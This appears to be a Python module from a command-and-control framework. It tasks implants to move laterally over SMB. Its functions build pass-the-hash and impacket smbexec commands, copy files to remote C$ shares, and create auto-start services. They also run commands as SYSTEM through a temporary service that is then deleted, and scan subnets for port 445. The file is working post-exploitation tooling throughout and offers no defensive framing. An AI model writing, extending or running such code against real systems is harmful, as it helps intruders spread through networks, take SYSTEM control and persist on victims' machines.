"""
SMB Execution — Execute commands over SMB
"""

import time
import base64
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class SMBExec:
    """
    SMB execution module
    
    Methods:
    - Execute commands over SMB
    - Copy files over SMB
    - Use impacket or built-in tools
    - Support for pass-the-hash
    """
    
    @staticmethod
    def execute(implant_id: str, target: str, command: str, 
                username: Optional[str] = None, password: Optional[str] = None,
                hash_value: Optional[str] = None, domain: str = "") -> Optional[int]:
        """
        Execute command over SMB
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username (optional)
            password: Password (optional)
            hash_value: NTLM hash (optional)
            domain: Domain name
            
        Returns:
            Task ID or None
        """
        if hash_value:
            # Pass-the-hash
            return manager.add_task(
                implant_id,
                f'pth-smbclient //{target}/C$ -U {username or "Administrator"} -p {hash_value} -c "{command}"'
            )
        elif username and password:
            return manager.add_task(
                implant_id,
                f'smbclient //{target}/C$ -U {username}%{password} -c "{command}"'
            )
        else:
            # Use current context
            return manager.add_task(
                implant_id,
                f'smbexec.py {target} "{command}"'
            )
    
    @staticmethod
    def execute_impacket(implant_id: str, target: str, command: str,
                         username: str = "Administrator", password: Optional[str] = None,
                         hash_value: Optional[str] = None, domain: str = "") -> Optional[int]:
        """
        Execute using impacket's smbexec
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username
            password: Password
            hash_value: NTLM hash
            domain: Domain name
            
        Returns:
            Task ID or None
        """
        if hash_value:
            return manager.add_task(
                implant_id,
                f'smbexec.py {domain}/{username}@{target} -hashes :{hash_value} "{command}"'
            )
        elif password:
            return manager.add_task(
                implant_id,
                f'smbexec.py {domain}/{username}:{password}@{target} "{command}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'smbexec.py {domain}/{username}@{target} "{command}"'
            )
    
    @staticmethod
    def copy_file(implant_id: str, target: str, source: str, destination: str,
                  username: Optional[str] = None, password: Optional[str] = None,
                  hash_value: Optional[str] = None) -> Optional[int]:
        """
        Copy file over SMB
        
        Args:
            implant_id: Beacon ID
            target: Target system
            source: Source path
            destination: Destination path
            username: Username (optional)
            password: Password (optional)
            hash_value: NTLM hash (optional)
            
        Returns:
            Task ID or None
        """
        if hash_value:
            return manager.add_task(
                implant_id,
                f'pth-smbclient //{target}/C$ -U {username or "Administrator"} -p {hash_value} -c "put {source} {destination}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'smbclient //{target}/C$ -U {username or "Administrator"}%{password or ""} -c "put {source} {destination}"'
            )
    
    @staticmethod
    def list_share(implant_id: str, target: str, share: str = "C$",
                   username: Optional[str] = None, password: Optional[str] = None,
                   hash_value: Optional[str] = None) -> Optional[int]:
        """
        List SMB share contents
        
        Args:
            implant_id: Beacon ID
            target: Target system
            share: Share name
            username: Username (optional)
            password: Password (optional)
            hash_value: NTLM hash (optional)
            
        Returns:
            Task ID or None
        """
        if hash_value:
            return manager.add_task(
                implant_id,
                f'pth-smbclient //{target}/{share} -U {username or "Administrator"} -p {hash_value} -c "ls"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'smbclient //{target}/{share} -U {username or "Administrator"}%{password or ""} -c "ls"'
            )
    
    @staticmethod
    def create_service(implant_id: str, target: str, name: str, path: str,
                       username: Optional[str] = None, password: Optional[str] = None,
                       hash_value: Optional[str] = None) -> Optional[int]:
        """
        Create service via SMB
        
        Args:
            implant_id: Beacon ID
            target: Target system
            name: Service name
            path: Service binary path
            username: Username (optional)
            password: Password (optional)
            hash_value: NTLM hash (optional)
            
        Returns:
            Task ID or None
        """
        cmd = f'sc create "{name}" binPath= "{path}" start= auto'
        return SMBExec.execute(implant_id, target, cmd, username, password, hash_value)
    
    @staticmethod
    def execute_as_system(implant_id: str, target: str, command: str,
                          username: Optional[str] = None, password: Optional[str] = None,
                          hash_value: Optional[str] = None) -> Optional[int]:
        """
        Execute command as SYSTEM via SMB
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username (optional)
            password: Password (optional)
            hash_value: NTLM hash (optional)
            
        Returns:
            Task ID or None
        """
        # Use sc to create a service that runs as SYSTEM
        service_name = f"temp_{int(time.time())}"
        cmd = f'sc create "{service_name}" binPath= "cmd.exe /c {command}" start= auto'
        
        task1 = SMBExec.execute(implant_id, target, cmd, username, password, hash_value)
        time.sleep(1)
        
        # Start the service
        task2 = SMBExec.execute(implant_id, target, f'sc start "{service_name}"', username, password, hash_value)
        time.sleep(2)
        
        # Delete the service
        task3 = SMBExec.execute(implant_id, target, f'sc delete "{service_name}"', username, password, hash_value)
        
        return task2
    
    @staticmethod
    def check_access(implant_id: str, target: str, username: Optional[str] = None,
                     password: Optional[str] = None, hash_value: Optional[str] = None) -> bool:
        """
        Check SMB access to target
        
        Args:
            implant_id: Beacon ID
            target: Target system
            username: Username (optional)
            password: Password (optional)
            hash_value: NTLM hash (optional)
            
        Returns:
            True if access successful
        """
        task_id = SMBExec.list_share(implant_id, target, "C$", username, password, hash_value)
        if not task_id:
            return False
        
        time.sleep(2)
        result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
        if result and result[0][0]:
            return "NT_STATUS_ACCESS_DENIED" not in result[0][0]
        return False
    
    @staticmethod
    def discover_hosts(implant_id: str, subnet: str = "192.168.1.0/24") -> Optional[int]:
        """
        Discover SMB hosts in subnet
        
        Args:
            implant_id: Beacon ID
            subnet: Subnet to scan
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'nmap -p445 --open {subnet} -oG - | grep 445'
        )
